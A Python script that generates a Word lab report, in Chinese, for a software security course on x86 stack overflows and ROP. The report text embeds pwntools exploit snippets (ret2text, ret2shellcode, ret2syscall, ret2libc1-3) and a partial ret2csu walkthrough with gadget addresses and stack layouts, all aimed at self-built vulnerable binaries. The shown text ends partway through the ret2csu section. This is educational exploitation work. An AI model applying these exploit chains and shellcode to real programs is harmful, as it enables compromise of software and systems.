#!/usr/bin/env python3
"""Build the Experiment 2A report (Word) with embedded exploit evidence."""

from __future__ import annotations

from pathlib import Path

from docx import Document
from docx.enum.section import WD_SECTION
from docx.enum.table import WD_TABLE_ALIGNMENT
from docx.enum.text import WD_ALIGN_PARAGRAPH, WD_LINE_SPACING
from docx.oxml import OxmlElement
from docx.oxml.ns import qn
from docx.shared import Cm, Pt, RGBColor

ROOT = Path(__file__).resolve().parent.parent
SUBMIT = ROOT.parent
IMG = ROOT / "artifacts" / "img"

NAME = "李柏谚"
STUDENT_ID = "202649210129022"
GIT_URL = "https://github.com/LiLisyn123/software-system-security-experiments"
DATE = "2026 年 12 月"
OUT = SUBMIT / f"{NAME}_{STUDENT_ID}_ex2A_report.docx"

BLUE = RGBColor(0x09, 0x69, 0xDA)
DARK = RGBColor(0x1F, 0x23, 0x28)
MUTED = RGBColor(0x57, 0x60, 0x6A)
GREEN = RGBColor(0x1A, 0x7F, 0x37)
HEADER_BG = "2F81F7"
CODE_BG = "F6F8FA"
ALT_BG = "F0F6FF"


def shade(cell, hex_color: str) -> None:
    tc_pr = cell._tc.get_or_add_tcPr()
    shd = OxmlElement("w:shd")
    shd.set(qn("w:val"), "clear")
    shd.set(qn("w:color"), "auto")
    shd.set(qn("w:fill"), hex_color)
    tc_pr.append(shd)


def cell_text(cell, text: str, bold: bool = False, color=None, size: float = 9,
              align=WD_ALIGN_PARAGRAPH.LEFT) -> None:
    cell.text = ""
    p = cell.paragraphs[0]
    p.alignment = align
    p.paragraph_format.space_after = Pt(2)
    p.paragraph_format.space_before = Pt(2)
    run = p.add_run(str(text))
    run.bold = bold
    run.font.name = "Microsoft YaHei"
    run.font.size = Pt(size)
    if color is not None:
        run.font.color.rgb = color


class Report:
    def __init__(self) -> None:
        self.doc = Document()
        self.doc.core_properties.title = "实验 2A：栈溢出与 ROP 利用"
        self.doc.core_properties.author = NAME
        self.doc.core_properties.subject = "《软件与系统安全》实验 2A 报告"
        self._setup_page()
        self._setup_styles()
        self._header_footer()

    def _setup_page(self) -> None:
        s = self.doc.sections[0]
        s.page_width = Cm(21.0)
        s.page_height = Cm(29.7)
        s.top_margin = Cm(2.0)
        s.bottom_margin = Cm(2.0)
        s.left_margin = Cm(2.2)
        s.right_margin = Cm(2.2)
        s.header_distance = Cm(1.0)
        s.footer_distance = Cm(1.0)
        s.different_first_page_header_footer = True

    def _setup_styles(self) -> None:
        normal = self.doc.styles["Normal"]
        normal.font.name = "Microsoft YaHei"
        normal.font.size = Pt(10.5)
        normal.paragraph_format.line_spacing = 1.35
        normal.paragraph_format.space_after = Pt(5)
        for name, size, color, before, after in (
            ("Heading 1", 17, BLUE, 14, 8),
            ("Heading 2", 13, DARK, 10, 4),
            ("Heading 3", 11, DARK, 8, 3),
        ):
            st = self.doc.styles[name]
            st.font.name = "Microsoft YaHei"
            st.font.size = Pt(size)
            st.font.bold = True
            st.font.color.rgb = color
            st.paragraph_format.space_before = Pt(before)
            st.paragraph_format.space_after = Pt(after)
            st.paragraph_format.keep_with_next = True

    def _header_footer(self) -> None:
        s = self.doc.sections[0]
        hp = s.header.paragraphs[0]
        hp.alignment = WD_ALIGN_PARAGRAPH.RIGHT
        r = hp.add_run("《软件与系统安全》实验 2A · 栈溢出与 ROP 利用")
        r.font.name = "Microsoft YaHei"
        r.font.size = Pt(8.5)
        r.font.color.rgb = MUTED

        fp = s.footer.paragraphs[0]
        fp.alignment = WD_ALIGN_PARAGRAPH.CENTER
        r = fp.add_run("第 ")
        r.font.name = "Microsoft YaHei"
        r.font.size = Pt(9)
        r.font.color.rgb = MUTED
        begin = OxmlElement("w:fldChar")
        begin.set(qn("w:fldCharType"), "begin")
        instr = OxmlElement("w:instrText")
        instr.set(qn("xml:space"), "preserve")
        instr.text = "PAGE"
        end = OxmlElement("w:fldChar")
        end.set(qn("w:fldCharType"), "end")
        run = fp.add_run()
        run._r.append(begin)
        run._r.append(instr)
        run._r.append(end)
        r = fp.add_run(" 页")
        r.font.name = "Microsoft YaHei"
        r.font.size = Pt(9)
        r.font.color.rgb = MUTED

    # -- building blocks -------------------------------------------------
    def p(self, text: str, size: float = 10.5, bold: bool = False, color=None,
          align=WD_ALIGN_PARAGRAPH.JUSTIFY, indent: bool = True,
          before: float = 0, after: float = 5) -> None:
        p = self.doc.add_paragraph()
        p.alignment = align
        p.paragraph_format.space_before = Pt(before)
        p.paragraph_format.space_after = Pt(after)
        if indent:
            p.paragraph_format.first_line_indent = Pt(21)
        r = p.add_run(text)
        r.font.name = "Microsoft YaHei"
        r.font.size = Pt(size)
        r.bold = bold
        if color is not None:
            r.font.color.rgb = color

    def bullet(self, text: str, size: float = 10.5) -> None:
        p = self.doc.add_paragraph()
        p.paragraph_format.left_indent = Cm(0.75)
        p.paragraph_format.first_line_indent = Cm(-0.45)
        p.paragraph_format.space_after = Pt(3)
        p.alignment = WD_ALIGN_PARAGRAPH.JUSTIFY
        r = p.add_run("• " + text)
        r.font.name = "Microsoft YaHei"
        r.font.size = Pt(size)

    def h1(self, text: str) -> None:
        self.doc.add_page_break()
        self.doc.add_heading(text, level=1)

    def h2(self, text: str) -> None:
        self.doc.add_heading(text, level=2)

    def h3(self, text: str) -> None:
        self.doc.add_heading(text, level=3)

    def code(self, text: str, size: float = 8.2) -> None:
        p = self.doc.add_paragraph()
        p.paragraph_format.left_indent = Cm(0.25)
        p.paragraph_format.space_before = Pt(3)
        p.paragraph_format.space_after = Pt(7)
        p.paragraph_format.line_spacing = 1.0
        pPr = p._p.get_or_add_pPr()
        shd = OxmlElement("w:shd")
        shd.set(qn("w:val"), "clear")
        shd.set(qn("w:color"), "auto")
        shd.set(qn("w:fill"), CODE_BG)
        pPr.append(shd)
        run = p.add_run(text.strip("\n"))
        run.font.name = "Consolas"
        run._element.rPr.rFonts.set(qn("w:eastAsia"), "Microsoft YaHei")
        run.font.size = Pt(size)
        run.font.color.rgb = RGBColor(0x24, 0x29, 0x2E)

    def table(self, headers: list[str], rows: list[list[str]], widths=None,
              font_size: float = 8.8) -> None:
        table = self.doc.add_table(rows=1, cols=len(headers))
        table.style = "Table Grid"
        table.alignment = WD_TABLE_ALIGNMENT.CENTER
        table.autofit = True
        tr_pr = table.rows[0]._tr.get_or_add_trPr()
        tbl_header = OxmlElement("w:tblHeader")
        tbl_header.set(qn("w:val"), "true")
        tr_pr.append(tbl_header)
        for i, h in enumerate(headers):
            cell = table.rows[0].cells[i]
            shade(cell, HEADER_BG)
            cell_text(cell, h, bold=True, color=RGBColor(0xFF, 0xFF, 0xFF),
                      size=font_size, align=WD_ALIGN_PARAGRAPH.CENTER)
        for row_index, row in enumerate(rows):
            cells = table.add_row().cells
            for i, value in enumerate(row):
                if row_index % 2 == 1:
                    shade(cells[i], ALT_BG)
                cell_text(cells[i], value, size=font_size)
        if widths:
            for i, width in enumerate(widths):
                for row in table.rows:
                    row.cells[i].width = Cm(width)
        self.doc.add_paragraph().paragraph_format.space_after = Pt(0)

    def figure(self, filename: str, caption: str, width: float = 16.0) -> None:
        p = self.doc.add_paragraph()
        p.alignment = WD_ALIGN_PARAGRAPH.CENTER
        p.paragraph_format.space_before = Pt(4)
        p.paragraph_format.space_after = Pt(3)
        p.add_run().add_picture(str(IMG / filename), width=Cm(width))
        cap = self.doc.add_paragraph()
        cap.alignment = WD_ALIGN_PARAGRAPH.CENTER
        cap.paragraph_format.space_after = Pt(8)
        r = cap.add_run(caption)
        r.font.name = "Microsoft YaHei"
        r.font.size = Pt(9)
        r.font.color.rgb = MUTED

    def cover(self) -> None:
        for _ in range(3):
            self.doc.add_paragraph()
        p = self.doc.add_paragraph()
        p.alignment = WD_ALIGN_PARAGRAPH.CENTER
        r = p.add_run("《软件与系统安全》")
        r.font.name = "Microsoft YaHei"
        r.font.size = Pt(22)
        r.font.color.rgb = MUTED

        p = self.doc.add_paragraph()
        p.alignment = WD_ALIGN_PARAGRAPH.CENTER
        p.paragraph_format.space_before = Pt(18)
        r = p.add_run("实验报告")
        r.font.name = "Microsoft YaHei"
        r.font.size = Pt(40)
        r.bold = True
        r.font.color.rgb = BLUE

        p = self.doc.add_paragraph()
        p.alignment = WD_ALIGN_PARAGRAPH.CENTER
        p.paragraph_format.space_before = Pt(16)
        r = p.add_run("实验 2A：栈溢出与 ROP 利用")
        r.font.name = "Microsoft YaHei"
        r.font.size = Pt(23)
        r.bold = True
        r.font.color.rgb = BLUE

        p = self.doc.add_paragraph()
        p.alignment = WD_ALIGN_PARAGRAPH.CENTER
        p.paragraph_format.space_before = Pt(10)
        r = p.add_run("六道课堂例题复现 + CTF-wiki 中级 ret2csu")
        r.font.name = "Microsoft YaHei"
        r.font.size = Pt(13)
        r.font.color.rgb = MUTED

        for _ in range(4):
            self.doc.add_paragraph()
        rows = [
            ["姓    名", NAME],
            ["学    号", STUDENT_ID],
            ["课程名称", "软件与系统安全"],
            ["实验项目", "实验 2A（栈溢出与 ROP 利用）"],
            ["完成内容", "ret2text / ret2shellcode / ret2syscall / ret2libc1-3 / ret2csu"],
            ["日    期", DATE],
            ["代码仓库", GIT_URL],
        ]
        self.table(["项目", "内容"], rows, widths=[3.6, 12.8], font_size=10)


def build() -> Report:
    r = Report()
    r.cover()

    # ---------------- abstract ----------------
    r.h1("摘要")
    r.p(
        "本实验围绕 Linux x86 栈溢出与 ROP（Return-Oriented Programming）展开，完成了课堂讲授的 "
        "ret2text、ret2shellcode、ret2syscall、ret2libc1、ret2libc2、ret2libc3 六道例题，"
        "并额外完成了 CTF-wiki 中级 ROP 中的 ret2csu。七道题均从 checksec、反汇编/调试、"
        "偏移计算开始，使用 pwntools 编写 exploit，最终在本机实际弹出 shell 并执行 id 验证。"
    )
    r.p(
        "实验环境为 Windows 11 + WSL2 Ubuntu 24.04，Linux 内核 6.18，glibc 2.39，"
        "GCC 13.3，pwntools 4.12；32 位题目使用 gcc -m32 编译，ret2csu 使用 64 位程序。"
        "课程讲解 PDF 未随附原始课堂二进制，因此本实验依据幻灯片中的漏洞模式重建了等价靶程序，"
        "所有 C 源码、汇编 gadget、编译脚本、exploit、日志和截图均在源码目录中，结果可重复。"
    )
    r.p(
        "关键词：栈溢出；ROP；ret2libc；ret2csu；pwntools；NX；ASLR；PLT/GOT",
        indent=False, color=MUTED,
    )
    r.p("报告结构", bold=True, indent=False, before=8, after=2)
    for line in (
        "1  实验概述与完成情况",
        "2  背景知识与实验方法",
        "3  ret2text",
        "4  ret2shellcode",
        "5  ret2syscall",
        "6  ret2libc1",
        "7  ret2libc2",
        "8  ret2libc3",
        "9  CTF-wiki 中级 ROP：ret2csu",
        "10  总结与方法论",
        "附录 A  构建、运行与提交说明",
    ):
        r.p(line, size=9.6, indent=False, after=1)

    # ---------------- 1 ----------------
    r.h1("1  实验概述与完成情况")
    r.h2("1.1  实验要求")
    r.p(
        "实验 2A 要求完成给定 ROP 攻击并写出 Writeup：复现课堂上讲授的 4~5 种 ROP 利用；"
        "再从 CTF-wiki 的中级或高级 ROP 中任选一题，写出正文不少于 4 页的报告。"
        "本实验选择把课堂六道题全部复现，并选择中级 ROP 的 ret2csu 作为拓展题。"
    )
    r.h2("1.2  完成情况")
    r.table(
        ["序号", "题目", "类型", "关键机制", "结果"],
        [
            ["1", "ret2text", "课堂例题", "覆盖返回地址到后门函数", "shell"],
            ["2", "ret2shellcode", "课堂例题", "固定 RWX 映射 + 注入 shellcode", "shell"],
            ["3", "ret2syscall", "课堂例题", "int 0x80 + execve 系统调用", "shell"],
            ["4", "ret2libc1", "课堂例题", "system@plt + 内置 /bin/sh", "shell"],
            ["5", "ret2libc2", "课堂例题", "gets 写入 /bin/sh + system@plt", "shell"],
            ["6", "ret2libc3", "课堂例题", "write 泄露 libc + 二次 ROP", "shell"],
            ["7", "ret2csu", "CTF-wiki 中级", "csu gadget 设置 rdi/rsi/rdx", "shell"],
        ],
        widths=[1.1, 3.4, 3.0, 7.2, 2.0],
    )
    r.p("七道题全部通过，运行日志见附录 A，终端结果截图分布在第 3~9 章。")
    r.h2("1.3  源码与目录")
    r.code(
        """李柏谚_202649210129022_ex2A_src/
├─ src/                 7 个靶程序 C 源码 + 2 个汇编 gadget 文件
├─ bin/                 编译后的 ELF（i386 / amd64）
├─ exp/                 pwntools exploit 脚本 + common.py + run_all.py
├─ lib32/libc.so.6      32 位运行库副本，保证偏移可复现
├─ lib64/libc.so.6      64 位运行库副本
├─ artifacts/           checksec、环境信息、运行日志、终端截图
├─ build.sh             一键编译与复制 libc
└─ tools/               生成报告和终端截图的脚本"""
    )
    r.p(
        "课程明确要求无需 README，因此构建、运行、Git 地址和提交说明全部放在本报告附录 A 中。"
    )
    r.h2("1.4  关于靶程序的说明")
    r.p(
        "工作区中只有《实验 2 讲解 2026.pdf》，没有课堂原始 ELF 或实验附件。为了完成可验证的复现，"
        "本实验按幻灯片中 ret2text/ret2shellcode/ret2syscall/ret2libc1-3 的漏洞模式重建了等价靶程序："
        "32 位、非 PIE、无 Canary、NX 按题目需要开启或关闭，使用 gets 制造栈溢出。"
        "ret2csu 需要 64 位 __libc_csu_init 风格 gadget；Ubuntu 24.04 的 GCC 13 已不再生成该函数，"
        "因此靶程序用一段独立汇编提供了与经典 csu gadget 等价的指令序列，并在第 9 章逐条说明。"
    )
    r.p(
        "如果更换为课程原始二进制，保护机制和偏移会变化，但分析方法和 exploit 结构不变；"
        "届时只需用 checksec、cyclic 和 ROPgadget 重新确定地址。"
    )

    # ---------------- 2 ----------------
    r.h1("2  背景知识与实验方法")
    r.h2("2.1  x86 栈帧与返回地址")
    r.p(
        "32 位 x86 使用 cdecl 调用约定：参数从右向左压栈，call 指令把下一条指令地址压栈，"
        "被调函数用 push ebp; mov ebp, esp 建立帧，用 leave; ret 恢复。函数局部缓冲区位于 ebp 之下，"
        "若 gets 不检查长度，输入可以依次覆盖局部变量、保存的 ebp 和返回地址，从而劫持 EIP。"
    )
    r.p(
        "64 位 System V 调用约定则把前六个整型参数放入 rdi、rsi、rdx、rcx、r8、r9，"
        "栈溢出后要让 ROP 链设置这些寄存器，而不能像 32 位那样简单地把参数排在返回地址后面。"
    )
    r.h2("2.2  二进制保护与 checksec")
    r.p(
        "RELRO 控制 GOT 是否可写；Canary 在返回地址前插入 cookie；NX/DEP 使数据页不可执行；"
        "PIE 随机化代码段基址；ASLR 随机化栈、堆、libc 等映射。ret2text、ret2syscall 和 ret2libc1/2 "
        "主要利用非 PIE 的固定地址；ret2libc3 与 ret2csu 需要泄露 libc 基址来对抗 ASLR；"
        "ret2shellcode 则利用程序中固定的可执行映射。"
    )
    r.table(
        ["程序", "架构", "RELRO", "Canary", "NX", "PIE"],
        [
            ["ret2text", "i386", "Partial", "No", "Enabled", "No"],
            ["ret2shellcode", "i386", "Partial", "No", "Disabled/RWX", "No"],
            ["ret2syscall", "i386", "Partial", "No", "Enabled", "No"],
            ["ret2libc1", "i386", "Partial", "No", "Enabled", "No"],
            ["ret2libc2", "i386", "Partial", "No", "Enabled", "No"],
            ["ret2libc3", "i386", "Partial", "No", "Enabled", "No"],
            ["ret2csu", "amd64", "Partial", "No", "Enabled", "No"],
        ],
        widths=[3.3, 1.7, 2.3, 2.0, 3.2, 2.8],
    )
    r.h2("2.3  实验方法")
    for text in (
        "用 pwn checksec 记录保护；用 objdump/GDB 查看栈帧和缓冲区距离。",
        "用 cyclic 生成模式串，触发崩溃后根据 EIP/RIP 或返回地址槽计算偏移；本实验也直接由反汇编的 ebp/rbp 偏移核对。",
        "用 ROPgadget 和 pwntools ROP/ELF 搜索 gadget、PLT、GOT 和符号地址。",
        "用 pwntools 编写 exp；在 shell 中执行 echo __PWNED__; id; exit 作为成功证据。",
        "对 ASLR 题目先泄露 libc 地址，再计算 system 和 /bin/sh；对固定映射题目直接跳转。",
    ):
        r.bullet(text)
    r.h2("2.4  偏移汇总")
    r.table(
        ["程序", "溢出函数", "缓冲区起点", "返回地址偏移"],
        [
            ["ret2text", "vuln", "ebp-0x48", "76 (0x4c)"],
            ["ret2shellcode", "vuln", "ebp-0x48", "76 (0x4c)"],
            ["ret2syscall", "vuln", "ebp-0x48", "76 (0x4c)"],
            ["ret2libc1", "vuln", "ebp-0x48", "76 (0x4c)"],
            ["ret2libc2", "vuln", "ebp-0x48", "76 (0x4c)"],
            ["ret2libc3", "vuln", "ebp-0x48", "76 (0x4c)"],
            ["ret2csu", "vuln", "rbp-0x40", "72 (0x48)"],
        ],
        widths=[3.3, 3.0, 4.0, 4.2],
    )

    # ---------------- 3 ----------------
    r.h1("3  ret2text")
    r.h2("3.1  漏洞与目标")
    r.p(
        "ret2text 的二进制中已经存在后门函数 backdoor()，它直接调用 system(\"/bin/sh\")。"
        "程序在 vuln() 中调用 gets 读取 64 字节缓冲区，未做长度检查；main() 只是打印提示并调用 vuln()。"
        "因此不需要注入代码，只需覆盖 vuln 的返回地址为 backdoor 的地址。"
    )
    r.table(
        ["符号/位置", "值", "说明"],
        [["backdoor", "0x08049186", "system(\"/bin/sh\") 后门"], ["vuln", "0x0804919f", "存在 gets 的函数"],
         ["返回地址偏移", "76", "缓冲区 ebp-0x48 到 ebp+4"], ["NX/PIE", "Enabled / No", "代码段不可写但可执行，地址固定"]],
        widths=[4.0, 4.5, 6.0],
    )
    r.h2("3.2  利用链")
    r.p(
        "payload 由 76 个填充字节和一个 4 字节地址组成。vuln 执行 leave; ret 时，ret 从栈顶取出 backdoor 地址，"
        "进程跳转到后门；后门内的 system 参数是二进制中固定的 /bin/sh 字符串。"
    )
    r.code(
        """e = ELF("bin/ret2text")
p = process(e.path)
p.recvuntil(b"input:")
payload = b"A" * 76 + p32(e.symbols["backdoor"])
p.sendline(payload)
p.sendline(b"echo __PWNED__; id; exit")"""
    )
    r.figure("01_ret2text.png", "图 3-1  ret2text 执行后得到 shell 并执行 id")
    r.p(
        "关键点是指针宽度：32 位地址 4 字节，76 字节偏移必须精确；返回地址要按小端序写入。"
        "本程序没有 PIE，因此 backdoor 的绝对地址固定为 0x08049186，不需要泄露。"
    )

    # ---------------- 4 ----------------
    r.h1("4  ret2shellcode")
    r.h2("4.1  漏洞与可执行区域")
    r.p(
        "ret2shellcode 的目标没有可直接调用的后门。为了让“把 shellcode 放进可执行区域再跳转”这一机制稳定可复现，"
        "靶程序在固定地址 0x13370000 用 mmap 建立一页 PROT_READ|PROT_WRITE|PROT_EXEC 映射，"
        "vuln 中的 gets 把输入读入栈缓冲区，随后 memcpy 把前 64 字节复制到该映射。"
        "栈缓冲区仍会发生溢出，因此返回地址可以被覆盖为 0x13370000。"
    )
    r.p(
        "这等价于幻灯片中“程序中恰好存在一个 rwx 区域并把输入复制进去”的情形。固定映射不受 ASLR 影响，"
        "只要求 shellcode 长度不超过 64 字节，且不包含换行符。"
    )
    r.h2("4.2  shellcode 与利用链")
    r.p(
        "使用 pwntools 的 shellcraft.i386.linux.sh() 生成 32 位 execve(\"/bin/sh\", 0, 0) shellcode，"
        "本环境长度为 44 字节；把 shellcode 放在 payload 开头，填充到偏移 76，再写入 0x13370000。"
        "memcpy 复制 payload 的前 64 字节，恰好覆盖整个 shellcode 和部分填充，不影响返回地址。"
    )
    r.code(
        """shellcode = asm(shellcraft.i386.linux.sh())   # 44 bytes
payload = shellcode.ljust(76, b"A") + p32(0x13370000)
p.recvuntil(b"input shellcode:")
p.sendline(payload)
p.sendline(b"echo __PWNED__; id; exit")"""
    )
    r.figure("02_ret2shellcode.png", "图 4-1  ret2shellcode 跳转到固定 RWX 映射并执行 shellcode")
    r.p(
        "本题的重点不是 ROP gadget，而是“数据段可执行”这一前提。现实中同时存在 rwx 映射和可控写入的情况很少，"
        "因此现代系统普遍启用 NX；ret2shellcode 主要用于理解 NX 的必要性。"
    )

    # ---------------- 5 ----------------
    r.h1("5  ret2syscall")
    r.h2("5.1  没有 system 时直接发系统调用")
    r.p(
        "ret2syscall 的二进制没有 system 函数，但数据段里有 /bin/sh 字符串。32 位 Linux 的 execve 系统调用号为 11，"
        "调用约定是 eax=11、ebx=指向 /bin/sh 的指针、ecx=0、edx=0，然后执行 int 0x80。"
        "因此需要用 ROP gadget 依次设置这四个寄存器。"
    )
    r.table(
        ["gadget", "地址", "作用"],
        [["pop eax; ret", "0x08049190", "设置系统调用号 11"],
         ["pop ebx; ret", "0x08049192", "设置 /bin/sh 指针"],
         ["pop ecx; ret", "0x08049194", "设置 argv=0"],
         ["pop edx; ret", "0x08049196", "设置 envp=0"],
         ["int 0x80; ret", "0x08049198", "进入内核"],
         ["binsh", "0x0804c010", "固定字符串 /bin/sh"]],
        widths=[4.2, 3.6, 6.8],
    )
    r.h2("5.2  利用链")
    r.code(
        """payload  = b"A" * 76
payload += p32(pop_eax) + p32(11)
payload += p32(pop_ebx) + p32(binsh)
payload += p32(pop_ecx) + p32(0)
payload += p32(pop_edx) + p32(0)
payload += p32(int80)"""
    )
    r.figure("03_ret2syscall.png", "图 5-1  ret2syscall 执行 execve 后得到 shell")
    r.p(
        "执行 execve 成功后进程映像被 /bin/sh 替换，ROP 链后续的 ret 不再执行；"
        "若系统调用失败，int 0x80 后的 ret 会继续使用栈上的数据，通常会崩溃。"
        "本题说明 ROP 不仅能调用库函数，也能直接调用内核接口。"
    )

    # ---------------- 6 ----------------
    r.h1("6  ret2libc1")
    r.h2("6.1  利用 libc 中的 system")
    r.p(
        "ret2libc1 的二进制中没有直接执行 system 的后门，但通过一个保留的 helper 调用导入了 system@plt，"
        "并且数据段中存在 /bin/sh。32 位 cdecl 下，system 的参数直接排在返回地址之后，"
        "所以可以把 system@plt 地址写到返回地址槽，再依次放一个伪返回地址和 /bin/sh 地址。"
    )
    r.table(
        ["符号", "地址", "说明"],
        [["system@plt", "0x08049050", "PLT 跳转到 libc system"], ["binsh", "0x0804c014", "数据段中的 /bin/sh"],
         ["偏移", "76", "vuln 缓冲区到返回地址"]],
        widths=[4.0, 4.0, 6.5],
    )
    r.code(
        """payload  = b"A" * 76
payload += p32(e.plt["system"]) + p32(0xDEADBEEF) + p32(e.symbols["binsh"])
p.sendline(payload)"""
    )
    r.figure("04_ret2libc1.png", "图 6-1  ret2libc1 调用 system@plt 得到 shell")
    r.p(
        "伪返回地址 0xDEADBEEF 只是 system 返回后的占位；实际拿到 shell 后不会正常返回。"
        "本题不需要 libc 基址，因为 system 通过 PLT 调用，而 /bin/sh 在非 PIE 二进制中地址固定。"
    )

    # ---------------- 7 ----------------
    r.h1("7  ret2libc2")
    r.h2("7.1  没有 /bin/sh 时先写入")
    r.p(
        "ret2libc2 删除了二进制中的 /bin/sh 字符串，但仍保留了 gets@plt 和 system@plt。"
        "因此需要先用 gets 把 /bin/sh 写进可写的 .bss，再调用 system。由于 gets 返回后栈顶是它的参数，"
        "需要借助一个 pop ebx; ret gadget 把参数弹出，才能把执行流交给 system。"
    )
    r.table(
        ["符号/gadget", "地址", "作用"],
        [["gets@plt", "0x08049040", "向 bss 写入 /bin/sh"],
         ["pop ebx; ret", "0x0804901e", "清理 gets 的参数并返回"],
         ["system@plt", "0x08049050", "执行 system"],
         ["bss", "0x0804c040", "可写目标缓冲区"]],
        widths=[4.2, 3.6, 6.6],
    )
    r.h2("7.2  两段式调用链")
    r.code(
        """payload  = b"A" * 76
payload += p32(e.plt["gets"]) + p32(pop_ebx) + p32(bss)
payload += p32(e.plt["system"]) + p32(0xDEADBEEF) + p32(bss)
p.sendline(payload)
p.sendline(b"/bin/sh")"""
    )
    r.p(
        "执行顺序：vuln 返回 gets；gets 把下一行 /bin/sh 写到 bss；gets 返回到 pop ebx；"
        "pop ebx 弹出 bss 参数；ret 进入 system；system 的返回地址是 0xDEADBEEF，参数是 bss。"
        "这体现了 32 位 ROP 中“用 gadget 清理 cdecl 参数”的常见技巧。"
    )
    r.figure("05_ret2libc2.png", "图 7-1  ret2libc2 先 gets 写入 /bin/sh 再调用 system")

    # ---------------- 8 ----------------
    r.h1("8  ret2libc3")
    r.h2("8.1  泄露 libc 基址")
    r.p(
        "ret2libc3 既没有 system，也没有 /bin/sh；并且 ASLR 会随机化 libc 基址。"
        "程序导入了 write 和 gets，因此第一段 ROP 可以调用 write(1, write@got, 4)，"
        "把 write 在 libc 中的真实地址输出到 stdout；随后返回到 main，重新触发 vuln，准备第二段。"
    )
    r.table(
        ["项目", "地址/偏移", "说明"],
        [["write@plt", "0x08049060", "泄露函数"], ["write@got", "0x0804c00c", "保存 write 的真实地址"],
         ["main", "0x080491bb", "第一阶段返回点"], ["gets@plt", "0x08049050", "第二阶段写入 /bin/sh"],
         ["libc write 偏移", "0x113a30", "Ubuntu glibc 2.39 i386"], ["libc system 偏移", "0x4f8d0", "Ubuntu glibc 2.39 i386"]],
        widths=[4.0, 4.0, 6.6],
    )
    r.h2("8.2  两阶段 exploit")
    r.code(
        """stage1  = b"A" * 76
stage1 += p32(e.plt["write"]) + p32(e.symbols["main"])
stage1 += p32(1) + p32(e.got["write"]) + p32(4)
p.sendline(stage1)
leak = p.recvn(4)
base = u32(leak) - libc.symbols["write"]
system = base + libc.symbols["system"]

stage2  = b"A" * 76
stage2 += p32(e.plt["gets"]) + p32(pop_ebx) + p32(bss)
stage2 += p32(system) + p32(0xDEADBEEF) + p32(bss)
p.sendline(stage2); p.sendline(b"/bin/sh")"""
    )
    r.figure("06_ret2libc3.png", "图 8-1  ret2libc3 泄露 write 地址后计算 system 并二次利用")
    r.p(
        "这次运行泄露到的 write 地址是随机的，但减去 libc 中固定的 write 偏移后，"
        "libc_base 以 0x...000 结尾；system 地址随之计算出来。第二阶段仍然使用 gets 把 /bin/sh 写入 bss，"
        "再跳转到 system。通过 GOT 泄露 + 返回 main + 二次 ROP，可以在 ASLR 开启时稳定利用。"
    )

    # ---------------- 9 ret2csu ----------------
    r.h1("9  CTF-wiki 中级 ROP：ret2csu")
    r.h2("9.1  题目背景与难点")
    r.p(
        "ret2csu 是 64 位 ROP 的经典中级技术。64 位 System V 下，函数参数放在 rdi、rsi、rdx 等寄存器中，"
        "而普通的小程序往往没有 pop rdi; pop rsi; pop rdx 这样的完整 gadget 序列。"
        "尤其是设置第三个参数 rdx 时，常常找不到可用的 pop rdx; ret。"
        "ret2csu 利用 __libc_csu_init 中编译器自动生成的两段 gadget：第一段弹出 6 个寄存器，"
        "第二段把 r12/r13/r14 分别搬到 edi/rsi/rdx，并通过 r15+rbx*8 间接调用一个函数指针。"
    )
    r.p(
        "本题的目标是 64 位、非 PIE、NX、Partial RELRO 的靶程序：vuln 中使用 gets 读入 64 字节缓冲区，"
        "main 设置 stdout 后调用 vuln；程序只导入 gets 和 write，没有 system，也没有 /bin/sh。"
        "利用分两阶段：先用 csu gadget 调用 write(1, write@got, 8) 泄露 libc；"
        "再返回 main，用 pop rdi + gets 把 /bin/sh 写入 bss，最后调用 libc 中的 system。"
    )
    r.h2("9.2  csu gadget 的两段结构")
    r.p(
        "第一段 csu_pop 依次弹出 rbx、rbp、r12、r13、r14、r15，然后 ret 到第二段 csu_call。"
        "第二段执行 mov rdx, r14; mov rsi, r13; mov edi, r12d; call qword ptr [r15+rbx*8]；"
        "调用返回后 rbx 加一，与 rbp 比较；相等则跳过循环，add rsp,8 后再弹出 6 个寄存器并 ret。"
        "把 rbp 设为 1、rbx 设为 0，可以保证只调用一次。"
    )
    r.code(
        """csu_pop:
    pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
csu_call:
    mov rdx, r14
    mov rsi, r13
    mov edi, r12d
    call qword ptr [r15 + rbx*8]
    add rbx, 1
    cmp rbp, rbx
    jne csu_call
    add rsp, 8
    pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret"""
    )
    r.p(
        "需要特别说明：Ubuntu 24.04 的 GCC 13 / glibc 2.39 不再为普通可执行文件生成 __libc_csu_init，"
        "因此本靶程序在 src/csu.S 中显式提供了与经典 csu 完全相同的指令序列，并在 build.sh 中与 C 源码一起链接。"
        "这不是“伪造一个 pop rdx”，而是把经典 csu gadget 的语义原样放入目标二进制；"
        "如果使用旧版 GCC 生成的真实 __libc_csu_init，gadget 地址不同，但两段结构和利用方法相同。"
    )
    r.h2("9.3  关键地址")
    r.table(
        ["符号/gadget", "地址", "用途"],
        [["csu_pop", "0x4011a8", "弹出 rbx/rbp/r12-r15"],
         ["csu_call", "0x4011b3", "设置 rdi/rsi/rdx 并间接调用"],
         ["pop rdi; ret", "0x4011d8", "第二阶段传递 gets/system 参数"],
         ["main", "0x401180", "第一阶段结束后重新触发 vuln"],
         ["write@got", "0x404000", "保存 libc write 地址"],
         ["gets@plt", "0x401050", "把 /bin/sh 写入 bss"],
         ["bss", "0x404060", "可写目标缓冲区"]],
        widths=[4.2, 3.8, 6.8],
    )
    r.h2("9.4  第一阶段：csu 调用 write")
    r.p(
        "栈溢出偏移为 72。第一阶段在返回地址处放 csu_pop，然后依次放 6 个值：rbx=0、rbp=1、r12=1、"
        "r13=write@got、r14=8、r15=write@got。接着放 csu_call，再放 7 个占位 qword，最后放 main。"
        "csu_call 的 call [r15+rbx*8] 即 call [write@got]，等价于调用 libc write；"
        "rdi=1、rsi=write@got、rdx=8，正好输出 write 的 8 字节地址。"
    )
    r.table(
        ["栈位置", "内容", "说明"],
        [["返回地址", "csu_pop", "进入第一段"],
         ["+0x08", "rbx = 0", "间接调用索引"],
         ["+0x10", "rbp = 1", "循环一次"],
         ["+0x18", "r12 = 1", "edi = 1（stdout）"],
         ["+0x20", "r13 = write@got", "rsi = 缓冲区"],
         ["+0x28", "r14 = 8", "rdx = 8 字节"],
         ["+0x30", "r15 = write@got", "call [r15]"],
         ["+0x38", "csu_call", "第二段"],
         ["+0x40 ... +0x70", "7 个 0", "add rsp,8 + 6 次 pop"],
         ["+0x78", "main", "泄露后重新执行"]],
        widths=[3.4, 5.2, 6.5],
    )
